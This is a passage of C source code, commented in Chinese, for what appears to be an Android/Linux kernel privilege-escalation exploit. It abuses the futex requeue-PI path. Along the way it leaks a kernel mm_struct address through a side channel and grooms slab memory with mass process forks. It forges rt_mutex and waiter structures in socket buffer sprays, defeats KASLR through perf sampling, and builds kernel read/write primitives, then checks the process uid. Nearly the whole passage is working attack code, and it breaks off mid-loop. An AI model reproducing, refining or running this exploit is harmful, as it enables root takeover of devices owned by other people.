  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  { int se = errno;
    long cr = fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
    int ce = errno;
    /* ★ 参照 Y7s owner_thread：LOCK_PI(f_chain) 返回后报告 owner_chain_done */
    owner_chain_done = (cr == 0) ? 1 : -1;
    printf("OWNER chain done ret=%ld errno=%d chain_done=%d\n", cr, ce, owner_chain_done); fflush(stdout);
    errno = se; }
  return NULL;
}
unsigned long long ks_scan_lo = 0xffffffc000000000ULL;

static long meminfo_kb(const char *key) {
  FILE *f = fopen("/proc/meminfo", "r");
  if (!f) return -1;
  char line[256]; long v = -1; size_t kl = strlen(key);
  while (fgets(line, sizeof line, f)) {
    if (strncmp(line, key, kl) == 0 && line[kl] == ':') { sscanf(line + kl + 1, "%ld", &v); break; }
  }
  fclose(f);
  return v;
}
static long memfree_kb(void) {
  FILE *f = fopen("/proc/meminfo", "r");
  if (!f) return -1;
  char line[256]; long v = -1;
  while (fgets(line, sizeof line, f)) {
    if (strncmp(line, "MemFree:", 8) == 0) { sscanf(line + 8, "%ld", &v); break; }
  }
  fclose(f);
  return v;
}

static int g_order = 3;
unsigned long long ks_scan_hi = 0xffffffc400000000ULL;
static uint64_t g_win_lo = 0xffffffdc80000000ULL;
static uint64_t g_win_hi = 0xffffffdf7ffff000ULL;
int main(int argc, char **argv){
  g_argv_g = argv;
  { int lf = open("/data/local/tmp/sel.log", O_WRONLY|O_CREAT|O_TRUNC|O_SYNC, 0644);
    if (lf >= 0) { dup2(lf, 1); dup2(lf, 2); close(lf); } }
  setvbuf(stdout, NULL, _IONBF, 0);

  if (argc >= 3) { g_win_lo = strtoull(argv[1],0,0); g_win_hi = strtoull(argv[2],0,0); }
  { const char *a=getenv("KS_SCAN_LO"), *b=getenv("KS_SCAN_HI");
    if (a) ks_scan_lo=strtoull(a,0,0); if (b) ks_scan_hi=strtoull(b,0,0); }
  { const char *o=getenv("KS_ORDER"); if (o) g_order=atoi(o);
    const char *bs=getenv("KS_BITSHIFT"); if (bs) g_bitshift=atoi(bs); }
  printf("WIN: 0x%llx - 0x%llx\n",(unsigned long long)g_win_lo,(unsigned long long)g_win_hi); fflush(stdout);
  setvbuf(stdout,NULL,_IONBF,0);
  if (argc > 1) g_lo = atoi(argv[1]);
  if (argc > 2) g_hi = atoi(argv[2]);
  if (argc > 2) g_delay_us  = atoi(argv[2]);
  printf("VER:SW2 word=%d\n", g_word); fflush(stdout);
  socketpair(AF_UNIX,SOCK_DGRAM,0,sv);
  if (pipe(g_pipe) != 0) { perror("pipe"); return 1; }
  /* ★ 把 g_pipe 搬到高位 fd，避免 scratch 线程的 dup2（fd 3..319）覆盖它 */
  { int r0 = fcntl(g_pipe[0], F_DUPFD, 400);
    int w0 = fcntl(g_pipe[1], F_DUPFD, 400);
    if (r0 >= 0 && w0 >= 0) { close(g_pipe[0]); close(g_pipe[1]);
      g_pipe[0] = r0; g_pipe[1] = w0;
      printf("PIPE moved to %d,%d\n", g_pipe[0], g_pipe[1]); fflush(stdout); } }
  /* ★ 页塑造：fork N 个子进程并用 /proc/<pid>/mem 钉住它们的 mm（mmgrab） */
  {
    int nfork = 0, pinned = 0;
    for (int i = 0; i < nfork; i++) {
      pid_t c = fork();
      if (c == 0) { for (;;) pause(); }        /* 子进程常驻 */
      if (c < 0) break;
      char path[64]; snprintf(path, sizeof path, "/proc/%d/mem", (int)c);
      int fd = open(path, O_RDONLY);
      if (fd >= 0) pinned++;
    }
    printf("VER:GROOM forked=%d pinned=%d\n", nfork, pinned); fflush(stdout);
  }
  if (!getenv("KS_LEAK")) {
    printf("SKIP-LEAK (no KS_LEAK)\n"); fflush(stdout);
    goto have_page;
  }
  /* ★ 让 bruteforce 扫描窗口 = 我们的窗口 */
  ks_scan_lo = (unsigned long long)g_win_lo;
  ks_scan_hi = (unsigned long long)g_win_hi;
  printf("LEAK enabled, scan %#llx-%#llx\n", ks_scan_lo, ks_scan_hi); fflush(stdout);
  /* ===== 按参考的顺序：子进程做碰撞检测 → 父进程 bruteforce → close 释放 → skb 回收 ===== */
  size_t mm = (size_t)-1;
  {
    /* ★ 按参考：先创建大量子进程填满 mm_struct slab，再成批释放 */
    enum { NOBJ = 0x8000 / MMSZ, NFILL = NOBJ * 32 };
    static pid_t fill_pid[NFILL];
    static int fill_fd[NFILL];
    int nfill = 0;
    for (int i = 0; i < NFILL/2; i++) {
      pid_t c = fork();
      if (c == 0) { for (;;) pause(); }
      if (c < 0) break;
      char pp[64]; snprintf(pp, sizeof pp, "/proc/%d/mem", (int)c);
      int fd = open(pp, O_RDONLY);
      if (fd < 0) { kill(c, SIGKILL); break; }
      fill_pid[nfill] = c; fill_fd[nfill] = fd; nfill++;
    }
    printf("FILL(pre) n=%d objs=%d MemFree=%ld\n", nfill, NOBJ, memfree_kb()); fflush(stdout);

    struct kernelsnitch_shared_state *ks =
        kernelsnitch_setup(MMSZ, (size_t)g_order, (size_t)(sysconf(_SC_NPROCESSORS_ONLN)), 4, 1, 0);   /* verbose=1 便于观察 */
    pid_t lc = fork();
    if (lc == 0) { kernelsnitch_find_collisions(ks); _exit(0); }
    char pmpath[64]; snprintf(pmpath, sizeof pmpath, "/proc/%d/mem", (int)lc);
    int memfd_leak = open(pmpath, O_RDONLY);
    int st; waitpid(lc, &st, 0);
    printf("LEAKCHILD pid=%d memfd=%d\\n", (int)lc, memfd_leak); fflush(stdout);
    /* 先填一半后再 fork 泄漏子进程，这里补另一半 */
    for (int i = 0; i < NFILL/2 && nfill < NFILL; i++) {
      pid_t c2 = fork();
      if (c2 == 0) { for (;;) pause(); }
      if (c2 < 0) break;
      char pp2[64]; snprintf(pp2, sizeof pp2, "/proc/%d/mem", (int)c2);
      int fd2 = open(pp2, O_RDONLY);
      if (fd2 < 0) { kill(c2, SIGKILL); break; }
      fill_pid[nfill] = c2; fill_fd[nfill] = fd2; nfill++;
    }
    printf("FILL(total)=%d MemFree=%ld Slab=%ld\n", nfill, memfree_kb(), meminfo_kb("Slab")); fflush(stdout);

    if (kernelsnitch_found_collisions(ks)) {
      /* 参考做的大小重试 */
      static const size_t try_sz[] = { 0x380, 0x378, 0x388, 0x370, 0x390,
                                       0x398, 0x3a0, 0x3a8, 0x3b0, 0x3b8,
                                       0x3c0, 0x3c8, 0x3d0, 0x3e0, 0x3f0, 0x400 };
      for (size_t si = 0; si < sizeof(try_sz)/sizeof(try_sz[0]) && mm == (size_t)-1; si++) {
        ks->mm_struct = (size_t)-1;
        ks->found = 0;
        ks->mm_struct_sz = try_sz[si];
        kernelsnitch_bruteforce(ks);
        size_t cand = ks->mm_struct;
        printf("KS sz=0x%zx mm=0x%zx", try_sz[si], cand);
        int aligned = (cand != (size_t)-1) && ((cand & (((uint64_t)1 << (12 + g_order)) - 1)) % try_sz[si]) == 0;
        int inmap   = (cand != (size_t)-1) && (cand >= g_win_lo) && (cand < g_win_hi);
        if (aligned && inmap) { mm = cand; printf("  ACCEPT\n"); }
        else printf("  reject (al=%d in=%d)\n", aligned, inmap);
        fflush(stdout);
      }
    } else {
      printf("collisions failed\\n"); fflush(stdout);
    }
    kernelsnitch_cleanup(ks);

    if (mm != (size_t)-1) {
      g_use_mm = 1;
      /* ★ 用泄漏到的 mm 作为读目标：mm->owner (offset 0x328) */
      { const char *ro = getenv("KS_MMOFF");
        /* ★ 修正：mm->owner = 0x328（mm_update_next_owner: ldr x8,[x0,#808]）
           原来写成 0x320 是错的，读到的不是 owner ✗ */
        g_read_target = (uint64_t)mm + (ro ? strtoull(ro,0,0) : 0x328); }
      printf("MMREAD target = mm+0x328 = %#llx (mm=%#llx)\n",
             (unsigned long long)g_read_target, (unsigned long long)mm); fflush(stdout);
      base = ((uint64_t)mm) & ~(((uint64_t)1 << (12 + g_order)) - 1);
      /* ---- 构造 skb payload ---- */
      static char skb[0x8000];
      memset(skb, 0x41, sizeof skb);
      uint64_t pl = base;                     /* payload_base = 页起始（delta=0） */
      { const char *ma = getenv("KS_MMADD");
        if (ma) { fake_lock = (uint64_t)mm + (uint64_t)strtoull(ma,0,0);
                  fake_w0   = fake_lock; }
        else    { fake_lock = pl + LOCK_OFF; fake_w0 = fake_lock; } }
      /* fake_w0 已在上面设为 fake_lock（自指）*/
      *(uint64_t*)(skb + LOCK_OFF + 0x00) = 0;              /* wait_lock */
      *(uint64_t*)(skb + LOCK_OFF + 0x08) = fake_lock;      /* rb_root */
      *(uint64_t*)(skb + LOCK_OFF + 0x10) = fake_lock;      /* rb_leftmost → 自指 */
      *(uint64_t*)(skb + LOCK_OFF + 0x18) = 0;              /* owner */
      /* ★ 自指结构：fake_w0 == fake_lock，一个 0x48 字节区域同时充当 lock 和 waiter
       *   +0x00 = 0          wait_lock（trylock）
       *   +0x08 = fake_lock  rb_root
       *   +0x10 = fake_lock  rb_leftmost  → 指向自己
       *   +0x18 = 0          owner
       *   +0x38 = fake_lock  waiter->lock == lock  ← 条件 3 自动成立
       *   +0x40 = 1000       prio
       */
      *(uint64_t*)(skb + LOCK_OFF + 0x38) = fake_lock;
      *(uint64_t*)(skb + LOCK_OFF + 0x40) = 1000;

      /* ---- 成批释放所有填充对象 ---- */
      {   /* 统计 kill+wait 之前仍存活的子进程数 */
          int alive = 0;
          for (int i = 0; i < nfill; i++) {
            char pb[64]; snprintf(pb, sizeof pb, "/proc/%d/stat", (int)fill_pid[i]);
            if (access(pb, F_OK) == 0) alive++;
          }
          printf("ALIVE_BEFORE=%d/%d\n", alive, nfill); fflush(stdout);
      }
      int kill_ok = 0, wait_ok = 0;
      for (int i = 0; i < nfill; i++) {
        close(fill_fd[i]);
        if (kill(fill_pid[i], SIGKILL) == 0) kill_ok++;
      }
      for (int i = 0; i < nfill; i++) {
        int st; if (waitpid(fill_pid[i], &st, 0) == fill_pid[i]) wait_ok++;
      }
      {   int alive = 0;
          for (int i = 0; i < nfill; i++) {
            char pb[64]; snprintf(pb, sizeof pb, "/proc/%d/stat", (int)fill_pid[i]);
            if (access(pb, F_OK) == 0) alive++;
          }
          printf("ALIVE_AFTER=%d/%d kill_ok=%d wait_ok=%d\n", alive, nfill, kill_ok, wait_ok);
          fflush(stdout);
      }
      printf("RELEASED fill=%d MemFree=%ld Slab=%ld\n", nfill, memfree_kb(), meminfo_kb("Slab")); fflush(stdout);

      /* ---- ★ 绑核：SLUB per-CPU 缓存与 buddy PCP 都是按 CPU 分的，
       *      释放与申请必须在同一个 CPU 上 ---- */
      { cpu_set_t cs; CPU_ZERO(&cs); CPU_SET(0, &cs);
        sched_setaffinity(0, sizeof cs, &cs); }
      printf("PINNED cpu0 MemFree=%ld\n", memfree_kb()); fflush(stdout);

      /* ---- pcp shaping ---- */
      int pcp[2]; socketpair(AF_UNIX, SOCK_STREAM, 0, pcp);
      send(pcp[0], skb, sizeof skb, 0);
      for (int i=0;i<4;i++) sched_yield();

      /* ---- 释放被泄漏的 mm ---- */
      /* ★★★ 先把所有 socket 建好（这一步很慢），再 close(memfd_leak)，
       *       让"释放 → 分配"的窗口压到最小 */
      enum { NSOCK = 32, NSEND = 16 };
      static int rvs[NSOCK][2];
      int sndbuf = 1<<20;
      for (int k = 0; k < NSOCK; k++) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, rvs[k]) != 0) { rvs[k][0]=rvs[k][1]=-1; continue; }
        setsockopt(rvs[k][0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof sndbuf);
      }
      printf("SOCKETS_READY Slab=%ld\n", meminfo_kb("Slab")); fflush(stdout);

      if (memfd_leak >= 0) { close(memfd_leak);
        printf("AFTER_CLOSE_LEAK Slab=%ld\n", meminfo_kb("Slab")); fflush(stdout); }
      close(pcp[0]); close(pcp[1]);

      /* ---- 回收：紧贴着释放，不做任何 yield ---- */
      int sent_tot = 0, partial = 0; ssize_t min_sent = -1, max_sent = 0;
      for (int k = 0; k < NSOCK; k++) {
        if (rvs[k][0] < 0) continue;
        for (int i = 0; i < NSEND; i++) {
          ssize_t sr = send(rvs[k][0], skb, sizeof skb, MSG_DONTWAIT);
          if (sr == (ssize_t)sizeof skb) { sent_tot++; if (min_sent < 0 || sr < min_sent) min_sent = sr; }
          else { if (sr > 0) { partial++; if (max_sent < sr) max_sent = sr; } break; }
        }
      }
      printf("RECLAIM_SENT=%d partial=%d min=%ld max=%ld (NSOCK=%d x NSEND=%d, want=%zu)\n", sent_tot, partial, (long)min_sent, (long)max_sent, NSOCK, NSEND, sizeof skb); fflush(stdout);
      printf("AFTER_RECLAIM MemFree=%ld Slab=%ld\n", memfree_kb(), meminfo_kb("Slab")); fflush(stdout);
      printf("RECLAIM done lock=0x%llx w0=0x%llx\\n",
             (unsigned long long)fake_lock, (unsigned long long)fake_w0); fflush(stdout);
      printf("base=0x%llx lock=0x%llx\\n",
             (unsigned long long)base, (unsigned long long)fake_lock); fflush(stdout);
      goto have_page;
    }
    return 1;
  }
have_page:;
  /* ★ 直接基于 KernelSnitch 给出的 mm_struct 地址：
   *   mm+0x00 mmap=0, mm+0x08 mm_rb=0
   *   mm+0x70 = 0                 → fake_lock+0x00 = wait_lock = 0 ✓
   *   mm+0x78 = &mmlist           → fake_lock+0x08 = rb_root ✓
   *   mm+0x80 = &mmlist           → fake_lock+0x10 = rb_leftmost = 合法指针 ✓
   *   mm+0x88 = 0                 → fake_lock+0x18 = owner = 0 ✓
   */
  /* 已在上面的 reclaim 段设置 fake_lock/fake_w0（参考顺序） */
  printf("base=0x%llx lock=0x%llx w0=0x%llx\n",
    (unsigned long long)base,(unsigned long long)fake_lock,(unsigned long long)fake_w0); fflush(stdout);
  /* payload：LOCK 段 + W0 段 */
  static char buf[SKB_SEND];
  for (int off=0; off+W0_OFF+0x80 < SKB_SEND; off+=32768){
    unsigned char *p=(unsigned char*)buf+off;
    *(uint64_t*)(p+LOCK_OFF+0x00)=0;          /* wait_lock */
    *(uint64_t*)(p+LOCK_OFF+0x08)=fake_w0;    /* waiters.rb_node */
    *(uint64_t*)(p+LOCK_OFF+0x10)=fake_w0;    /* rb_leftmost */
    *(uint64_t*)(p+LOCK_OFF+0x18)=0;          /* owner=NULL */
    /* ★ 坑3: 伪造 waiter (w0) 的 prio 写 1000（超级不优），
     *   保证我们的 W(prio=120) 永远是 top waiter → 触发 [11] 分支 */
    *(uint64_t*)(p+W0_OFF+0x00)=1;            /* w0.__rb_parent_color = 1 (black, no parent) */
    *(uint64_t*)(p+W0_OFF+0x08)=0;
    *(uint64_t*)(p+W0_OFF+0x10)=0;
    *(uint64_t*)(p+W0_OFF+0x30)=0;            /* w0.task = NULL */
    *(uint64_t*)(p+W0_OFF+0x38)=fake_lock;    /* w0.lock = fake_lock */
    *(uint64_t*)(p+W0_OFF+0x40)=1000;         /* ★★ w0.prio = 1000 */
    *(uint64_t*)(p+W0_OFF+0x00)=1;            /* fake_waiter 黑节点 */
    *(uint64_t*)(p+W0_OFF+0x08)=0;
    *(uint64_t*)(p+W0_OFF+0x10)=0;
    *(uint64_t*)(p+W0_OFF+0x38)=fake_lock;    /* fake_waiter->lock */
  }
  /* ★ 旧的 2000 次 DGRAM 喷溅已删除：它会在正确的 reclaim 之后
   *   用旧 buf 的内容重新覆盖我们刚回收的页。 */
  printf("sprayed=0 (old spray disabled, using reference reclaim)\n"); fflush(stdout);
  /* EDEADLK */
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;
  pthread_t tw,to;
  /* ★ 启动 scratch 线程（提供 dummy），由 main 测量其栈底 */
  {
    pthread_t ts;
    pthread_create(&ts, NULL, scratch_min, NULL);
    { int w=0; while(!g_scm.ready && w<5000){ usleep(1000); w++; } }
    int tid = g_scm.tid;
    uint64_t base = 0;
    for (int attempt = 0; attempt < 4 && base == 0; attempt++) {
      if (perf_setup(tid) != 0) { usleep(5000); continue; }
      g_scm.cmd = 1;
      { int w2=0; while (g_scm.cmd != 3 && w2 < 500) { usleep(1000); w2++; } }
      usleep(10000);
      uint64_t b = perf_stack_base(tid);
      perf_close();
      if (b >= 0xffffff8010000000ULL && b < 0xffffffc000000000ULL) base = b;
    }
    g_dwin = base + 0x3CB0;
    printf("SCRATCH_MIN tid=%d base=%#llx win=%#llx\n", tid,
           (unsigned long long)base, (unsigned long long)g_dwin); fflush(stdout);
    g_scm.cmd = 2;
  }
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  /* ★ 必须等 owner_thread 真正阻塞在 f_chain 上，否则 requeue 成不了环 */
  { int k; char wcbuf[128];
    for (k = 0; k < 3000; k++) {
      char pp[128]; wcbuf[0] = 0;
      snprintf(pp, sizeof pp, "/proc/self/task/%d/wchan", owner_tid);
      FILE *f = fopen(pp, "r");
      if (f) { if (fgets(wcbuf, sizeof wcbuf, f)) { char *nl=strchr(wcbuf,'\n'); if(nl)*nl=0; } fclose(f); }
      if (wcbuf[0] && strcmp(wcbuf, "0") != 0) break;
      usleep(1000);
    }
    printf("OWNER_WCHAN=%s (waited %d ms)\n", wcbuf, k);
    fflush(stdout);
    usleep(50000);   /* ★ 让 A 稳定停在 f_chain 的 rt_mutex 等待上 */
  }
  { int w = 0; while (!waiter_sampled && w < 20000) { usleep(1000); w++; } }
  {   /* ★ perf 采样得到 stack_base → W = stack_base + 0x3CE0 */
      uint64_t sb = perf_stack_base(waiter_tid);
      uint64_t rb = perf_raw_sp(waiter_tid);        /* ★ 原始 SP，用于标定 K */
      if (sb) {
        g_W = sb + 0x3CE0ULL;
        if (rb) { g_K = (long)((sb + 0x3CB0ULL) - rb);
          printf("CALIB K=%#lx masked=%#llx raw=%#llx\n",
                 (unsigned long)g_K,(unsigned long long)sb,(unsigned long long)rb); fflush(stdout); }
        printf("PERF stack_base=%#llx  W=%#llx\n",
               (unsigned long long)sb, (unsigned long long)g_W);
        { uint64_t sl = perf_compute_slide();
          { const char *sv = getenv("KS_SLIDE");
            if (sv) { uint64_t ov = strtoull(sv,0,0);
              printf("SLIDE-OVERRIDE=%#llx (perf gave %#llx)\n",
                     (unsigned long long)ov,(unsigned long long)sl); fflush(stdout);
              sl = ov; } }
          /* ★★★ 参照 Y7s 参考实现的 stop-line：
             如果 slide 未解析成功（perf 没有给出可信结果），
             必须在任何链触发之前直接退出，绝不带着错误地址去触发链。*/
          if (sl == 0) {
            printf("KASLR-UNRESOLVED-ABORT (perf 无可信结果，未触发链)\n"); fflush(stdout);
            _exit(97);
          }
          /* ★ 最小实验：写 *(misc_list.next) = g_dwin（一个有效指针） */
          g_sel   = 0xffffff800a57a558ULL + sl;   /* &misc_list.head.next */
          g_misclist = g_sel;
          g_sel_slide = sl;
          g_uhid_slot = 0xffffff800a610c88ULL + sl;
          g_bootid_data = 0xffffff800a57a328ULL + sl;  /* boot_id ctl_table.data */
          { const char *bd = getenv("KS_BOOTID_DATA");
            if (bd) { uint64_t bv = strtoull(bd,0,0);
              printf("BOOTID-DATA=%#llx (was %#llx)\n",
                     (unsigned long long)bv,(unsigned long long)g_bootid_data);
              fflush(stdout); g_bootid_data = bv; } }
          g_init_task   = 0xffffff800a4cd900ULL + sl;  /* init_task */
          { const char *rt = getenv("KS_READ");
            /* ★ 读目标 = 静态地址 + slide（默认 init_task+comm = "swapper"）*/
            if (g_use_mm && !getenv("KS_NOMO")) { /* 保持 main 设的 mm+off */ }
            else if (rt && !strcmp(rt, "ZERO")) g_read_target = 0;
            else if (rt && !strncmp(rt, "RAW:", 4)) g_read_target = strtoull(rt+4,0,0);
            else if (!g_use_mm || getenv("KS_NOMO")) g_read_target = (rt ? strtoull(rt,0,0) : 0xffffff800a4cd8b8ULL) + sl; }
          printf("UHID slot=%#llx\n",(unsigned long long)g_uhid_slot); fflush(stdout);
          g_child = g_dwin;                        /* 写出的值 = scratch 窗口 */
          printf("MINEXP misc_list=%#llx R=%#llx\n",
                 (unsigned long long)g_sel, (unsigned long long)g_child); fflush(stdout);
          g_minor = 255;
          printf("PERF misc_list=%#llx minor=%u\n",
                 (unsigned long long)g_sel, g_minor);
          fflush(stdout);
        }
      } else {
        printf("PERF failed to sample waiter_tid=%d -- aborting (g_W=0)\n", waiter_tid);
        fflush(stdout);
        return 1;          /* ★ g_W==0 时绝不能触发链：word13 会写成 -0x30 */
      }
      fflush(stdout);
  }
  usleep(100000);
  {   /* ★ 验证每个线程的 wchan（阻塞在哪个内核函数） */
      DIR *d = opendir("/proc/self/task");
      struct dirent *de;
      int shown = 0;
      while (d && (de = readdir(d)) && shown < 8) {
        if (de->d_name[0] == '.') continue;
        char pg[128]; char wc[128] = "-";
        snprintf(pg, sizeof pg, "/proc/self/task/%s/wchan", de->d_name);
        FILE *wf = fopen(pg, "r");
        if (wf) { if (fgets(wc, sizeof wc, wf)) { char *nl=strchr(wc,'\n'); if(nl)*nl=0; } fclose(wf); }
        char st[128] = "-";
        snprintf(pg, sizeof pg, "/proc/self/task/%s/stat", de->d_name);
        FILE *sf = fopen(pg, "r");
        if (sf) { if (fgets(st, sizeof st, sf)) { char *p2 = strrchr(st, ')'); if (p2 && p2[1]==' ') memmove(st, p2+2, strlen(p2+2)+1); } fclose(sf); }
        printf("TID %s state=[%.2s] wchan=%s\n", de->d_name, st, wc); fflush(stdout);
        shown++;
      }
      if (d) closedir(d);
  }
  if (pipe(g_scpipe) != 0) { perror("scpipe"); }
  if (getenv("KS_NOSC")) {
    printf("KS_NOSC: 跳过 scratch 线程（二分实验）\n"); fflush(stdout);
    goto skip_scratch;
  }
  /* ★ 等 slide 就绪后再启动 scratch（它们的 fops 载荷需要 +slide）*/
  { int w=0; while (g_sel_slide == 0 && w < 20000) { usleep(1000); w++; }
    printf("SLIDE-READY %#llx (waited %dms)\n",(unsigned long long)g_sel_slide,w); fflush(stdout); }
  /* ★ 启动 B(fops) 与 C(miscdevice) 两个 scratch 线程，由 main 测量 */
  {
    pthread_t tb, tc;
    pthread_attr_t at3; pthread_attr_init(&at3);
    pthread_attr_setstacksize(&at3, 0x20000);   /* ★ 固定 128KB，栈底间距可预测 */
    pthread_create(&tb, &at3, scratch_sc2, &g_sB);
    pthread_create(&tc, &at3, scratch_sc2, &g_sC);
    pthread_attr_destroy(&at3);
    struct sc2 *arr[2] = { &g_sB, &g_sC };
    for (int i = 0; i < 2; i++) {
      int w=0; while(!arr[i]->ready && w<5000){ usleep(1000); w++; }
      uint64_t base = 0;
      for (int at2 = 0; at2 < 4 && base == 0; at2++) {
        if (perf_setup(arr[i]->tid) != 0) { usleep(5000); continue; }
        arr[i]->cmd = 1;
        { int w2=0; while (arr[i]->cmd != 3 && w2 < 500) { usleep(1000); w2++; } }
        usleep(10000);
        uint64_t b = perf_stack_base(arr[i]->tid);
        perf_close();
        if (b >= 0xffffff8010000000ULL && b < 0xffffffc000000000ULL) base = b;
      }
      arr[i]->win = base + 0x3CB0;
      printf("SC2 %d tid=%d base=%#llx win=%#llx\n", i, arr[i]->tid,
             (unsigned long long)base, (unsigned long long)arr[i]->win); fflush(stdout);
    }
    g_bwin = g_sB.win; g_cwin = g_sC.win;
    printf("SC2 B=%#llx C=%#llx\n",(unsigned long long)g_bwin,(unsigned long long)g_cwin); fflush(stdout);
    g_sB.cmd = 2; g_sC.cmd = 2;
  }

  skip_scratch:;
  /* ★★★ 参照 Y7s main_y7s.c run_route()：
     最多 32 次 requeue 重试，EDEADLK 视为成功，
     干净的 requeue（ret>0）视为失败并立即放弃。 */
  long r = -1; int eno = 0; int hit = 0;
  for (int t = 1; t <= 32; t++) {
    errno = 0;
    r = fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
    eno = errno;
    if (r < 0 && eno == 35) { hit = 1;
      printf("REQUEUE try=%d ret=%ld errno=%d  -> EDEADLK (hit)\n",t,r,eno); fflush(stdout);
      break; }
    if (r > 0) {
      printf("REQUEUE try=%d ret=%ld  -> clean requeue (fail, stop)\n",t,r); fflush(stdout);
      break; }
    if (eno != 11 && eno != 110) {
      printf("REQUEUE try=%d ret=%ld errno=%d -> give up\n",t,r,eno); fflush(stdout);
      break; }
    usleep(5000);
  }
  if (hit) {
    r = -1; eno = 35; errno = 35;   /* ★ 必须同时设置 errno，后续判断用的是 errno */
    /* 参照 Y7s 尝试唤醒 waiter；但本机返回 EINVAL(22) 且会覆盖 errno，
       所以先保存/恢复 errno，且失败不视为致命 */
    { int se = errno;
      long wr = fop(f_wait, 1 /* FUTEX_WAKE */, 1, (void*)0, (void*)0, 0);
      int we = errno;
      printf("WAKE waiter ret=%ld errno=%d\n", wr, we); fflush(stdout);
      errno = se;   /* ★ 恢复，避免把 EDEADLK 状态覆盖成 EINVAL ✗ */
    }
  }
  printf("REQUEUE done hit=%d ret=%ld errno=%d\n",hit,r,eno); fflush(stdout);
  { const char *liveness = getenv("KS_LIVE");
    if (liveness && !(r == -1 && errno == 35)) {
      printf("ARMING-FAILED (ret=%ld errno=%d) -- 本次运行无效\n", r, errno); fflush(stdout);
      goto have_verdict;
    } else if (liveness) {
      printf("ARMING-OK (EDEADLK)\n"); fflush(stdout);
    } }
  done_edeadlk=1;
  { int w=0; while(!armed && w<8000){ usleep(1000); w++; } }
  usleep(200000);   /* 给 pselect 200ms 进入内核并完成拷贝 */
  printf("forged=%d armed=%d\n",forged,armed); fflush(stdout);
  {   /* ★ 验证 waiter 线程现在阻塞在 pselect6（进内核了） */
      char pg[128]; char wc[128] = "-";
      snprintf(pg, sizeof pg, "/proc/self/task/%d/wchan", waiter_tid);
      FILE *wf = fopen(pg, "r");
      if (wf) { if (fgets(wc, sizeof wc, wf)) { char *nl=strchr(wc,'\n'); if(nl)*nl=0; } fclose(wf); }
      printf("WAITER_WCHAN=%s\n", wc); fflush(stdout);
  }
  usleep(300000);
  struct sched_attr_k at;
  for (int st = 0; st < 2; st++) {
    { int w=0; while (!armed && w < 30000) { usleep(1000); w++; }
      printf("WAIT-ARMED stage=%d armed=%d waited=%dms\n", st, armed, w); fflush(stdout); }
    usleep(200000);
    printf("TRIGGER stage=%d armed=%d\n", st, armed); fflush(stdout);
    if (st == 1 && !getenv("KS_CHAIN")) { printf("STAGE1 不触发链\n"); fflush(stdout); }
    for(int i=0;i<((st==0||getenv("KS_CHAIN"))?4:0);i++){
      memset(&at,0,sizeof at); at.size=sizeof at; at.sched_policy=SCHED_BATCH;
      at.sched_nice=(i%2)?-5:5; errno=0;
      long sr=syscall(SYS_sched_setattr, waiter_tid, &at, 0);
      printf("sched_setattr[%d.%d] ret=%ld errno=%d\n",st,i,sr,errno); fflush(stdout);
    }
    armed = 0;
    { ssize_t ww = write(g_pipe[1], "x", 1); (void)ww; }
    /* ★ 紧盯着 armed 变化（stage 1 重新 park 后立即返回）*/
    { int w3=0; while (!armed && w3 < 5000) { sched_yield(); w3++; } }
  }
  { /* ★ 提权验证：打印自己的 uid */
    printf("SELF uid=%d euid=%d gid=%d\n", getuid(), geteuid(), getgid()); fflush(stdout);
  }
  { /* ★ 读原语验证：读 /proc/sys/kernel/random/boot_id，看是否反映 KS_READ 处的内存 */
    char buf[128]; memset(buf,0,sizeof buf);
    FILE *f = fopen("/proc/sys/kernel/random/boot_id","r");
    if (f) { if (fgets(buf,sizeof buf,f)) { char *nl=strchr(buf,'\n'); if(nl)*nl=0; } fclose(f); }
    printf("REAL_TARGET=%#llx\n", (unsigned long long)g_read_target); fflush(stdout);
    printf("BOOT_ID1='%s'\n", buf); fflush(stdout);
    { const char *vf = getenv("KS_VERIFY");
      if (vf) {
        /* ★ 同一次运行内立即验证 slide：读到的前 8 字节必须是 "swapper" */
        int ok = 1;
        const char *want = "swapper";
        char a[8]; memset(a,0,sizeof a);
        for (int i = 0, j = 0; buf[i] && j < 16; i++) {
          int d=-1; char ch=buf[i];
          if (ch>='0'&&ch<='9') d=ch-'0';
          else if (ch>='a'&&ch<='f') d=ch-'a'+10;
          else if (ch>='A'&&ch<='F') d=ch-'A'+10;
          if (d<0) continue;
          if ((j&1)==0) a[j/2]= (char)(d<<4); else a[j/2]=(char)(a[j/2]|d);
          j++;
        }
        for (int i=0;i<7;i++) if (a[i]!=want[i]) { ok=0; break; }
        printf("VERIFY-%s\n", ok ? "OK" : "FAIL"); fflush(stdout);
      } }
    { char b2[128]; memset(b2,0,sizeof b2);
      FILE *g = fopen("/proc/sys/kernel/random/boot_id","r");
      if (g) { if (fgets(b2,sizeof b2,g)) { char *nl=strchr(b2,'\n'); if(nl)*nl=0; } fclose(g); }
      printf("BOOT_ID2='%s'\n", b2); fflush(stdout); }
    printf("READ_TARGET=%#llx\n", (unsigned long long)g_read_target); fflush(stdout);
  }
  { const char *tp = getenv("KS_TWOPHASE");
    if (tp) {
      char sb2[128]; memset(sb2,0,sizeof sb2);
      { FILE *tf = fopen("/proc/sys/kernel/random/boot_id","r");
        if (tf) { if (fgets(sb2,sizeof sb2,tf)) { char *nl=strchr(sb2,'\n'); if(nl)*nl=0; } fclose(tf); } }
      { FILE *lg = fopen("/data/local/tmp/two.log","a");
        if (lg) { fprintf(lg,"\n=== TWOPHASE run pid=%d boot_id=%s\n",(int)getpid(),sb2); fclose(lg); } }
      unsigned char bb[8] = {0}; int hi = 0, ni = 0;
      for (const char *q = sb2; *q && ni < 8; q++) {
        int d = -1;
        if (*q >= '0' && *q <= '9') d = *q - '0';
